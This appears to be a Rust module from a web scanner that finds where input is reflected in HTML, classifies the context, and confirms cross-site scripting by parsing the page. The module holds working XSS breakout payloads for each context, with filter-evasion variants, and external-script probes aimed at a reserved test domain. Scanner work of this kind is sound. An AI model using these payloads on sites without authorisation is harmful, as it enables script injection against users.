//! Reflection engine: locate a payload echo in a response and classify the
//! context it landed in (HTML body, tag, attribute, comment, script string,
//! JS code, CSS). Pure — takes bytes, returns contexts.

/// Where an echo of the payload was found and what surrounds it.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum ReflectContext {
    /// Inside element text: `>ECHO<`
    HtmlText,
    /// Text of an element whose content is not markup (`<title>`,
    /// `<textarea>`, …): it has to be closed first.
    RawText(&'static str),
    /// Inside a tag name/structure: `<EC...`
    InsideTag,
    /// Inside a quoted attribute value: `attr="ECHO"`
    AttrDouble,
    /// Inside a single-quoted attribute value: `attr='ECHO'`
    AttrSingle,
    /// Inside an unquoted attribute: `attr=ECHO`
    AttrUnquoted,
    /// Inside an HTML comment: `<!-- ECHO -->`
    Comment,
    /// Inside a <script> block string literal
    ScriptString,
    /// Inside <script> code (not a string)
    ScriptCode,
    /// Inside <style> content
    Style,
}

/// All occurrences of `needle` (ASCII case-insensitive) with classified contexts.
pub fn find_reflections(body: &[u8], needle: &[u8]) -> Vec<(usize, ReflectContext)> {
    let mut out = Vec::new();
    if needle.is_empty() {
        return out;
    }
    let text = String::from_utf8_lossy(body);
    let lower_text = text.to_ascii_lowercase();
    let lower_needle = String::from_utf8_lossy(needle).to_ascii_lowercase();
    let mut from = 0;
    while let Some(rel) = lower_text[from..].find(&lower_needle) {
        let pos = from + rel;
        out.push((pos, classify(body, pos)));
        from = pos + needle.len().max(1);
    }
    out
}

/// Classify the context at byte offset `pos` by scanning the document from the
/// start the way a browser does. (Looking backwards from `pos` is fooled by
/// `>` in an attribute value and by quotes in text.)
fn classify(body: &[u8], pos: usize) -> ReflectContext {
    let find = |needle: &[u8], from: usize| {
        body.get(from..)?
            .windows(needle.len())
            .position(|w| w.eq_ignore_ascii_case(needle))
            .map(|i| from + i)
    };
    let mut i = 0;
    loop {
        // Text up to the next tag.
        let Some(lt) = find(b"<", i).filter(|lt| *lt < pos) else {
            return ReflectContext::HtmlText;
        };
        if body[lt..].starts_with(b"<!--") {
            match find(b"-->", lt + 4).filter(|end| *end < pos) {
                Some(end) => i = end + 3,
                None => return ReflectContext::Comment,
            }
            continue;
        }
        let closing = body.get(lt + 1) == Some(&b'/');
        let name_at = lt + 1 + usize::from(closing);
        if !body
            .get(name_at)
            .is_some_and(|c| c.is_ascii_alphabetic() || matches!(c, b'!' | b'?'))
        {
            i = lt + 1; // a lone `<` is text
            continue;
        }
        let mut k = name_at;
        while k < body.len() && !body[k].is_ascii_whitespace() && !matches!(body[k], b'/' | b'>') {
            k += 1;
        }
        if pos < k {
            return ReflectContext::InsideTag;
        }
        let name = String::from_utf8_lossy(&body[name_at..k]).to_ascii_lowercase();
        // Attributes: `=` starts a value, which is quoted or ends at a space.
        let mut in_value = false;
        loop {
            if k >= pos {
                return if in_value {
                    ReflectContext::AttrUnquoted
                } else {
                    ReflectContext::InsideTag
                };
            }
            match body[k] {
                b'>' => break,
                quote @ (b'"' | b'\'') if in_value && body[k - 1] == b'=' => {
                    match find(&[quote], k + 1).filter(|end| *end < pos) {
                        Some(end) => k = end,
                        None if quote == b'"' => return ReflectContext::AttrDouble,
                        None => return ReflectContext::AttrSingle,
                    }
                    in_value = false;
                }
                b'=' => in_value = true,
                c if c.is_ascii_whitespace() => in_value = false,
                _ => {}
            }
            k += 1;
        }
        i = k + 1;
        let raw = RAW_TEXT_ELEMENTS.iter().find(|raw| **raw == name);
        if closing || (raw.is_none() && name != "script" && name != "style") {
            continue;
        }
        // Content that is not markup runs to the matching end tag.
        if let Some(end) = find(format!("</{name}").as_bytes(), i).filter(|end| *end < pos) {
            i = end;
            continue;
        }
        return match raw {
            Some(raw) => ReflectContext::RawText(raw),
            None if name == "style" => ReflectContext::Style,
            None => match quote_context(&body[i..pos]) {
                ReflectContext::AttrDouble | ReflectContext::AttrSingle => {
                    ReflectContext::ScriptString
                }
                _ => ReflectContext::ScriptCode,
            },
        };
    }
}

/// Elements whose content the parser treats as text (besides `script` and
/// `style`, which have contexts of their own).
const RAW_TEXT_ELEMENTS: &[&str] = &[
    "title", "textarea", "noscript", "iframe", "xmp", "noembed", "noframes",
];

/// Host of the external-script probe: the marker under a reserved domain.
fn external_script_host(marker: &str) -> String {
    format!("{}.vane-xss.test", marker.to_ascii_lowercase())
}

/// Given the script code before the echo position, decide by quote parity
/// whether it is inside a string.
fn quote_context(zone: &[u8]) -> ReflectContext {
    let mut dq = 0u32;
    let mut sq = 0u32;
    for &b in zone {
        match b {
            b'"' => dq += 1,
            b'\'' => sq += 1,
            _ => {}
        }
    }
    if dq % 2 == 1 {
        ReflectContext::AttrDouble
    } else if sq % 2 == 1 {
        ReflectContext::AttrSingle
    } else if zone.contains(&b'=') {
        ReflectContext::AttrUnquoted
    } else {
        ReflectContext::InsideTag
    }
}

/// Breakout payloads per reflection context. Every payload embeds `marker`
/// as a bare JavaScript identifier so [`confirm_execution`] can prove that the
/// browser would treat it as code (not text, not an attribute value, not a
/// string literal). Several shapes per context cover common filters (angle
/// brackets allowed but quotes encoded, `script` keyword blocked, etc.).
pub fn breakout_probe(context: ReflectContext, marker: &str) -> Vec<Vec<u8>> {
    let m = marker;
    let list: Vec<String> = match context {
        ReflectContext::HtmlText => vec![
            format!("<script>{m}</script>"),
            format!("<img src=x onerror={m}>"),
            format!("<svg onload={m}>"),
            format!("<details open ontoggle={m}>"),
            // Filters that only look at the first line.
            format!("x\n<script>{m}</script>"),
        ],
        ReflectContext::RawText(element) => vec![
            format!("</{element}><script>{m}</script>"),
            format!("</{element}><img src=x onerror={m}>"),
        ],
        ReflectContext::AttrDouble => vec![
            format!("\"><script>{m}</script>"),
            format!("\" autofocus onfocus={m} x=\""),
            format!("\"><img src=x onerror={m}>"),
            format!("javascript:{m}"),
            format!("//{}/x.js", external_script_host(m)),
        ],
        ReflectContext::AttrSingle => vec![
            format!("'><script>{m}</script>"),
            format!("' autofocus onfocus={m} x='"),
            format!("'><img src=x onerror={m}>"),
            format!("javascript:{m}"),
            format!("//{}/x.js", external_script_host(m)),
        ],
        ReflectContext::AttrUnquoted => vec![
            format!("x autofocus onfocus={m} "),
            format!("x><script>{m}</script>"),
            format!("javascript:{m}"),
            format!("//{}/x.js", external_script_host(m)),
        ],
        ReflectContext::InsideTag => vec![
            format!("x onmouseover={m} "),
            format!("><script>{m}</script>"),
        ],
        ReflectContext::Comment => vec![
            format!("--><script>{m}</script>"),
            format!("--!><img src=x onerror={m}>"),
        ],
        ReflectContext::ScriptString => vec![
            format!("'-{m}-'"),
            format!("\"-{m}-\""),
            format!("\\'-{m}//"),
            format!("\\\"-{m}//"),
            format!("`-{m}-`"),
            format!("</script><script>{m}</script>"),
        ],
        ReflectContext::ScriptCode => vec![format!(";{m};"), m.to_string()],
        ReflectContext::Style => vec![
            format!("</style><script>{m}</script>"),
            format!("</style><img src=x onerror={m}>"),
        ],
    };
    list.into_iter().map(String::into_bytes).collect()
}

/// How a confirmed payload reaches execution.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum ExecutionSink {
    /// The marker is code inside a JavaScript `<script>` element.
    ScriptElement,
    /// The marker is code inside an inline event-handler attribute.
    EventHandler,
    /// The marker is code inside a `javascript:` URL in a navigable attribute.
    JavascriptUrl,
    /// A script element loads its code from a host named by the input.
    ExternalScript,
}

impl ExecutionSink {
    pub fn describe(self) -> &'static str {
        match self {
            ExecutionSink::ScriptElement => "a script element",
            ExecutionSink::EventHandler => "an inline event handler",
            ExecutionSink::JavascriptUrl => "a javascript: URL",
            ExecutionSink::ExternalScript => "a script loaded from an attacker-chosen host",
        }
    }
}

/// Markup probes for a parameter that refuses plain text, one per element a
/// filter may allow.
pub fn markup_probes(marker: &str) -> Vec<Vec<u8>> {
    let m = marker;
    let mut out = breakout_probe(ReflectContext::HtmlText, m);
    out.extend(
        [
            format!("<iframe src=\"javascript:{m}\"></iframe>"),
            format!("<a href=\"javascript:{m}\">x</a>"),
            format!("<body onload={m}>"),
        ]
        .map(String::into_bytes),
    );
    out
}

/// Prove that `marker` would execute in a browser rendering `body`.
///
/// The body is parsed with a spec-compliant HTML5 parser, so encoded markup
/// (`&lt;script&gt;`), payloads trapped inside attribute values, `<textarea>`
/// / `<title>` RCDATA, and comments never count. A hit requires the marker to
/// be a standalone identifier in *code position* (outside JS strings and
/// comments) inside one of:
///
/// - a JavaScript `<script>` element (not JSON/template script types),
/// - an `on*` event-handler attribute,
/// - a `javascript:` URL in a navigable attribute (`href`, `src`, `action`, …).
///
/// Elements under `<noscript>` or `<template>` are inert and ignored.
pub fn confirm_execution(body: &[u8], marker: &str) -> Option<ExecutionSink> {
    if marker.is_empty() {
        return None;
    }
    let text = String::from_utf8_lossy(body);
    // Fast reject: the marker must appear (possibly entity-encoded inside an
    // attribute, which the parser will decode — but the identifier itself is
    // alphanumeric so it always appears literally).
    if !text
        .to_ascii_lowercase()
        .contains(&marker.to_ascii_lowercase())
    {
        return None;
    }
    let doc = scraper::Html::parse_document(&text);
    for node in doc.tree.nodes() {
        let Some(el) = scraper::ElementRef::wrap(node) else {
            continue;
        };
        if is_inert(&el) {
            continue;
        }
        let name = el.value().name();
        if name.eq_ignore_ascii_case("script") && is_javascript_type(&el) {
            // The whole address must be controlled: a marker further along a
            // fixed one only picks another file on the same trusted host.
            let external = el.value().attr("src").is_some_and(|src| {
                let src = src.trim().to_ascii_lowercase();
                let host = src.trim_start_matches("https:").trim_start_matches("http:");
                host.strip_prefix("//").is_some_and(|rest| {
                    rest.split(['/', '?', '#']).next() == Some(&external_script_host(marker))
                })
            });
            if external {
                return Some(ExecutionSink::ExternalScript);
            }
            let code: String = el.text().collect();
            if js_marker_in_code(&code, marker) {
                return Some(ExecutionSink::ScriptElement);
            }
        }
        for (attr, value) in el.value().attrs() {
            let attr = attr.to_ascii_lowercase();
            if attr.starts_with("on") && attr.len() > 2 && js_marker_in_code(value, marker) {
                return Some(ExecutionSink::EventHandler);
            }
            if is_navigable(name, &attr) {
                if let Some(code) = javascript_url_code(value) {
                    if js_marker_in_code(&code, marker) {
                        return Some(ExecutionSink::JavascriptUrl);
                    }
                }
            }
        }
    }
    None
}

/// Backwards-compatible boolean form of [`confirm_execution`].
pub fn executed(body: &[u8], marker: &[u8]) -> bool {
    confirm_execution(body, &String::from_utf8_lossy(marker)).is_some()
}

/// Second-order variant used by the stored-XSS revisit pass. Identical rules
/// to [`confirm_execution`]: the stored payload must render as live code.
pub fn detonates(body: &[u8], marker: &[u8]) -> bool {
    executed(body, marker)
}

fn is_navigable(element: &str, attr: &str) -> bool {
    match attr {
        "href" | "xlink:href" => matches!(element, "a" | "area"),
        "src" => matches!(element, "iframe" | "frame" | "embed"),
        "action" => element == "form",
        "formaction" => matches!(element, "button" | "input"),
        "data" => element == "object",
        _ => false,
    }
}

fn is_inert(el: &scraper::ElementRef<'_>) -> bool {
    el.ancestors()
        .filter_map(scraper::ElementRef::wrap)
        .any(|a| matches!(a.value().name(), "noscript" | "template"))
}

fn is_javascript_type(el: &scraper::ElementRef<'_>) -> bool {
    match el.value().attr("type") {
        None => true,
        Some(t) => {
            let t = t.trim().to_ascii_lowercase();
            t.is_empty()
                || t == "module"
                || matches!(
                    t.split(';').next().unwrap_or("").trim(),
                    "text/javascript"
                        | "application/javascript"
                        | "application/ecmascript"
                        | "text/ecmascript"
                        | "text/jscript"
                        | "application/x-javascript"
                )
        }
    }
}

/// The script part of a `javascript:` URL, after the browser's URL
/// preprocessing (leading whitespace/control chars stripped, tabs/newlines
/// removed, scheme case-insensitive) and percent-decoding.
fn javascript_url_code(value: &str) -> Option<String> {
    let cleaned: String = value
        .trim_start_matches(|c: char| c <= ' ')
        .chars()
        .filter(|c| !matches!(c, '\t' | '\n' | '\r'))
        .collect();
    if cleaned.len() < 11 || !cleaned[..11].eq_ignore_ascii_case("javascript:") {
        return None;
    }
    Some(percent_decode_lossy(&cleaned[11..]))
}

fn percent_decode_lossy(s: &str) -> String {
    let b = s.as_bytes();
    let mut out = Vec::with_capacity(b.len());
    let mut i = 0;
    while i < b.len() {
        if b[i] == b'%' && i + 2 < b.len() {
            let hex = |c: u8| (c as char).to_digit(16);
            if let (Some(h), Some(l)) = (hex(b[i + 1]), hex(b[i + 2])) {
                out.push((h * 16 + l) as u8);
                i += 3;
                continue;
            }
        }
        out.push(b[i]);
        i += 1;
    }
    String::from_utf8_lossy(&out).into_owned()
}

/// True when `marker` occurs in `src` as a standalone identifier in code
/// position: not inside a string/template literal, comment, or regex-free
/// literal, and not glued to other identifier characters. Template literal
/// `${…}` substitutions are code.
pub fn js_marker_in_code(src: &str, marker: &str) -> bool {
    let s = src.as_bytes();
    let m = marker.as_bytes();
    if m.is_empty() || s.len() < m.len() {
        return false;
    }
    #[derive(Clone, Copy, PartialEq)]
    enum St {
        Code,
        Single,
        Double,
        Template,
        LineComment,
        BlockComment,
    }
    let is_ident = |c: u8| c.is_ascii_alphanumeric() || c == b'_' || c == b'$';
    let mut st = St::Code;
    // Brace depth stack for template substitutions: when a `${` opens inside a
    // template we push the current code brace depth and return to Template
    // when the matching `}` closes.
    let mut tmpl_stack: Vec<u32> = Vec::new();
    let mut depth: u32 = 0;
    let mut i = 0;
    while i < s.len() {
        let c = s[i];
        match st {
            St::Code => {
                if s[i..].len() >= m.len()
                    && s[i..i + m.len()].eq_ignore_ascii_case(m)
                    && (i == 0 || !is_ident(s[i - 1]))
                    && s.get(i + m.len()).is_none_or(|n| !is_ident(*n))
                {
                    return true;
                }
                match c {
                    b'\'' => st = St::Single,
                    b'"' => st = St::Double,
                    b'`' => st = St::Template,
                    b'/' if s.get(i + 1) == Some(&b'/') => {
                        st = St::LineComment;
                        i += 1;
                    }
                    b'/' if s.get(i + 1) == Some(&b'*') => {
                        st = St::BlockComment;
                        i += 1;
                    }
                    b'<' if s[i..].starts_with(b"<!--") => {
                        // HTML-like comment opener is a line comment in
                        // classic scripts.
                        st = St::LineComment;
                    }
                    b'{' => depth += 1,
                    b'}' => {
                        if tmpl_stack.last() == Some(&depth) {
                            tmpl_stack.pop();
                            st = St::Template;
                        } else {
                            depth = depth.saturating_sub(1);
                        }
                    }
                    _ => {}
                }
            }
            St::Single | St::Double => {
                let q = if st == St::Single { b'\'' } else { b'"' };
                if c == b'\\' {
                    i += 2;
                    continue;
                }
                if c == q || c == b'\n' {
                    st = St::Code;
                }
            }
            St::Template => {
                if c == b'\\' {
                    i += 2;
                    continue;
                }
                if c == b'`' {
                    st = St::Code;
                } else if c == b'$' && s.get(i + 1) == Some(&b'{') {
                    tmpl_stack.push(depth);
                    st = St::Code;
                    i += 1;
                }
            }
            St::LineComment => {
                if c == b'\n' || c == b'\r' || s[i..].starts_with("\u{2028}".as_bytes()) {
                    st = St::Code;
                }
            }
            St::BlockComment => {
                if c == b'*' && s.get(i + 1) == Some(&b'/') {
                    st = St::Code;
                    i += 1;
                }
            }
        }
        i += 1;
    }
    false
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn classifies_text_context() {
        let body = b"<html><body>Hello USERNAME here</body></html>";
        let refs = find_reflections(body, b"USERNAME");
        assert_eq!(refs.len(), 1);
        assert_eq!(refs[0].1, ReflectContext::HtmlText);
    }

    #[test]
    fn classifies_double_quoted_attr() {
        let body = b"<input value=\"USERNAME\">";
        let refs = find_reflections(body, b"USERNAME");
        assert_eq!(refs[0].1, ReflectContext::AttrDouble);
    }

    #[test]
    fn classifies_script_string() {
        let body = b"<script>var x = \"USERNAME\";</script>";
        let refs = find_reflections(body, b"USERNAME");
        assert_eq!(refs[0].1, ReflectContext::ScriptString);
    }

    #[test]
    fn classifies_comment() {
        let body = b"<!-- USERNAME -->";
        assert_eq!(
            find_reflections(body, b"USERNAME")[0].1,
            ReflectContext::Comment
        );
    }

    #[test]
    fn execution_marker_detected_in_script() {
        let body = b"<p>hi</p><script>vaneMARKER42()</script>";
        assert!(executed(body, b"vaneMARKER42"));
        assert!(!executed(b"<p>vaneMARKER42</p>", b"vaneMARKER42"));
    }

    #[test]
    fn multiple_reflections_found() {
        let body = b"<a href=USERNAME>x</a><div>USERNAME</div>";
        assert_eq!(find_reflections(body, b"USERNAME").len(), 2);
    }

    #[test]
    fn detonates_accepts_script_and_event_handlers() {
        assert!(detonates(b"<script>MARK()</script>", b"MARK"));
        assert!(detonates(b"<img src=x onerror=MARK()>", b"MARK"));
        assert!(detonates(b"<img src=x onerror=\"MARK()\">", b"MARK"));
        assert!(detonates(b"<svg onload='MARK()'>", b"MARK"));
        // A plain-text echo does not execute.
        assert!(!detonates(b"<p>MARK</p>", b"MARK"));
        // A marker in a benign attribute value does not execute.
        assert!(!detonates(b"<a title=\"MARK\">x</a>", b"MARK"));
        // HTML-escaped markup is text, not a live tag.
        assert!(!detonates(
            b"<li>&lt;img src=x onerror=MARK()&gt;</li>",
            b"MARK"
        ));
        assert!(!detonates(
            b"<li>&lt;script&gt;MARK()&lt;/script&gt;</li>",
            b"MARK"
        ));
    }

    #[test]
    fn confirm_rejects_marker_in_script_string() {
        // Reflection inside a string literal is not code.
        assert!(!executed(
            b"<script>var q = \"vaneX1\";</script>",
            b"vaneX1"
        ));
        // Escaped quote keeps the marker in the string.
        assert!(!executed(
            b"<script>var q = '\\'-vaneX1-\\'';</script>",
            b"vaneX1"
        ));
        // Unescaped breakout makes it code.
        assert!(executed(
            b"<script>var q = ''-vaneX1-'';</script>",
            b"vaneX1"
        ));
    }

    #[test]
    fn confirm_rejects_markup_inside_attribute_value() {
        // `"` encoded, `<` not: the payload stays inside the attribute value.
        let body = b"<input value=\"&quot;><script>vaneX2</script>\">";
        assert!(!executed(body, b"vaneX2"));
        // Real breakout.
        let body = b"<input value=\"\"><script>vaneX2</script>\">";
        assert!(executed(body, b"vaneX2"));
    }

    #[test]
    fn confirm_rejects_rcdata_comments_and_inert_containers() {
        assert!(!executed(
            b"<textarea><script>vaneX3</script></textarea>",
            b"vaneX3"
        ));
        assert!(!executed(
            b"<title><script>vaneX3</script></title>",
            b"vaneX3"
        ));
        assert!(!executed(b"<!-- <script>vaneX3</script> -->", b"vaneX3"));
        assert!(!executed(
            b"<noscript><script>vaneX3</script></noscript>",
            b"vaneX3"
        ));
        assert!(!executed(
            b"<template><script>vaneX3</script></template>",
            b"vaneX3"
        ));
        assert!(!executed(
            b"<script type=\"application/json\">{\"a\": vaneX3}</script>",
            b"vaneX3"
        ));
    }

    #[test]
    fn confirm_requires_identifier_boundaries_and_code_position() {
        assert!(!executed(b"<script>xvaneX4y()</script>", b"vaneX4"));
        assert!(!executed(b"<script>// vaneX4\n</script>", b"vaneX4"));
        assert!(!executed(b"<script>/* vaneX4 */</script>", b"vaneX4"));
        assert!(executed(b"<script>`${vaneX4}`</script>", b"vaneX4"));
        assert!(!executed(b"<script>`vaneX4`</script>", b"vaneX4"));
    }

    #[test]
    fn confirm_event_handler_and_javascript_url() {
        assert_eq!(
            confirm_execution(b"<img src=x onerror=vaneX5>", "vaneX5"),
            Some(ExecutionSink::EventHandler)
        );
        assert_eq!(
            confirm_execution(b"<a href=\" JaVaScRiPt:vaneX5\">x</a>", "vaneX5"),
            Some(ExecutionSink::JavascriptUrl)
        );
        // javascript: in a non-navigable attribute is inert.
        assert_eq!(
            confirm_execution(b"<a title=\"javascript:vaneX5\">x</a>", "vaneX5"),
            None
        );
        // Event handler with the marker inside a string is not execution.
        assert_eq!(
            confirm_execution(b"<b onclick=\"log('vaneX5')\">x</b>", "vaneX5"),
            None
        );
    }

    #[test]
    fn single_quoted_attribute_payloads_use_single_quotes() {
        let p = breakout_probe(ReflectContext::AttrSingle, "M");
        assert!(p.iter().all(|p| !p.starts_with(b"\"")));
    }

    #[test]
    fn raw_text_elements_are_closed_before_the_payload() {
        for element in ["title", "textarea", "noscript"] {
            let page = |v: &str| format!("<html><body><{element}> {v} </{element}></body></html>");
            let found = find_reflections(page("vaneX1").as_bytes(), b"vaneX1");
            assert_eq!(found[0].1, ReflectContext::RawText(element));
            let payloads = breakout_probe(found[0].1, "vaneX1");
            let hit = |p: &[u8]| {
                confirm_execution(page(&String::from_utf8_lossy(p)).as_bytes(), "vaneX1")
            };
            assert!(payloads.iter().any(|p| hit(p).is_some()), "{element}");
            assert!(
                hit(b"<script>vaneX1</script>").is_none(),
                "{element} without closing"
            );
        }
    }

    #[test]
    fn script_tag_attributes_and_external_sources() {
        let classify = |page: &str| find_reflections(page.as_bytes(), b"vaneX2")[0].1;
        assert_eq!(
            classify("<script src=\"http://cdn.test/vaneX2\"></script>"),
            ReflectContext::AttrDouble
        );
        assert_eq!(
            classify("<style x='vaneX2'></style>"),
            ReflectContext::AttrSingle
        );

        let load = |src: &str| {
            confirm_execution(
                format!("<script src=\"{src}\"></script>").as_bytes(),
                "vaneX2",
            )
        };
        assert_eq!(
            load("//vanex2.vane-xss.test/x.js"),
            Some(ExecutionSink::ExternalScript)
        );
        assert_eq!(load("http://cdn.test///vanex2.vane-xss.test/x.js"), None);
        assert_eq!(load("/js/vaneX2.js"), None);
    }

    #[test]
    fn contexts_after_misleading_markup() {
        let classify = |page: &str| find_reflections(page.as_bytes(), b"ZQ")[0].1;
        assert_eq!(
            classify("<iframe src='data:text/html, <h1>x</h1>' a='ZQ'></iframe>"),
            ReflectContext::AttrSingle
        );
        assert_eq!(
            classify("<p title=\"a > b\">it's ZQ</p>"),
            ReflectContext::HtmlText
        );
        assert_eq!(
            classify("<script>if(a<b){x='ZQ'}</script>"),
            ReflectContext::ScriptString
        );
        assert_eq!(
            classify("<script>a</script><b>ZQ</b>"),
            ReflectContext::HtmlText
        );
        assert_eq!(classify("<!-- <b> --><i>ZQ"), ReflectContext::HtmlText);
        assert_eq!(classify("<!-- > ZQ -->"), ReflectContext::Comment);
        assert_eq!(classify("<ZQ>"), ReflectContext::InsideTag);
        assert_eq!(classify("<a b=1 ZQ>"), ReflectContext::InsideTag);
        assert_eq!(classify("<a href=/x/ZQ>"), ReflectContext::AttrUnquoted);
        assert_eq!(classify("1 < 2 ZQ"), ReflectContext::HtmlText);
    }

    #[test]
    fn javascript_urls_count_only_where_browsers_follow_them() {
        let hit = |page: &str| confirm_execution(page.as_bytes(), "vaneX3").is_some();
        assert!(hit("<a href=\"javascript:vaneX3\">x</a>"));
        assert!(hit("<iframe src=\"javascript:vaneX3\"></iframe>"));
        assert!(!hit("<script src=\"javascript:vaneX3\"></script>"));
        assert!(!hit("<link rel=stylesheet href=\"javascript:vaneX3\">"));
        assert!(!hit("<img src=\"javascript:vaneX3\">"));
    }
}
